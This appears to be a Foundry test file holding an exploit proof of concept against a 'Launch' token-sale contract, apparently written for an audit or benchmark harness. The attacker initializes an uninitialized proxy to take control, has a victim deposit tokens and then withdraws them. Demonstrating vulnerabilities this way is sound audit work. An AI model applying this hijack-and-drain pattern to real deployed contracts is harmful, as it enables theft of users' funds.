// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract SimpleProxy_267_L00_r4 {
    address public implementation;
    constructor(address _impl) { implementation = _impl; }
    fallback() external payable {
        address impl = implementation;
        assembly {
            calldatacopy(0, 0, calldatasize())
            let result := delegatecall(gas(), impl, 0, calldatasize(), 0, 0)
            returndatacopy(0, 0, returndatasize())
            switch result
            case 0 { revert(0, returndatasize()) }
            default { return(0, returndatasize()) }
        }
    }
}

contract Exploit_267_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _victim(user1);
        _measureToken(address(currency));

        Launch impl = new Launch();
        SimpleProxy_267_L00_r4 proxy = new SimpleProxy_267_L00_r4(address(impl));
        Launch fresh = Launch(address(proxy));
        _protocol(address(proxy));

        bytes memory initData = abi.encodeWithSelector(
            Launch.initialize.selector, attacker, testLaunchId, attacker, uint8(18)
        );
        vm.startPrank(attacker);
        bool ok = _bypass("attacker initializes uninitialized proxy", address(proxy), initData);
        vm.stopPrank();
        assertTrue(ok, "initialize hijack failed");

        _setupAndDrain(fresh, attacker, pk);
    }

    function _setupAndDrain(Launch fresh, address attacker, uint256 pk) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(attacker);
        fresh.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
        vm.stopPrank();

        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequestWithSigner(abi.encode(req), pk);
        vm.startPrank(user1);
        currency.approve(address(fresh), 1000e18);
        fresh.participate(req, sig);
        vm.stopPrank();

        vm.startPrank(attacker);
        fresh.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
        fresh.withdraw(address(currency), 1000e18);
        vm.stopPrank();

        assertGt(currency.balanceOf(attacker), 0, "attacker gained no funds");
    }
}
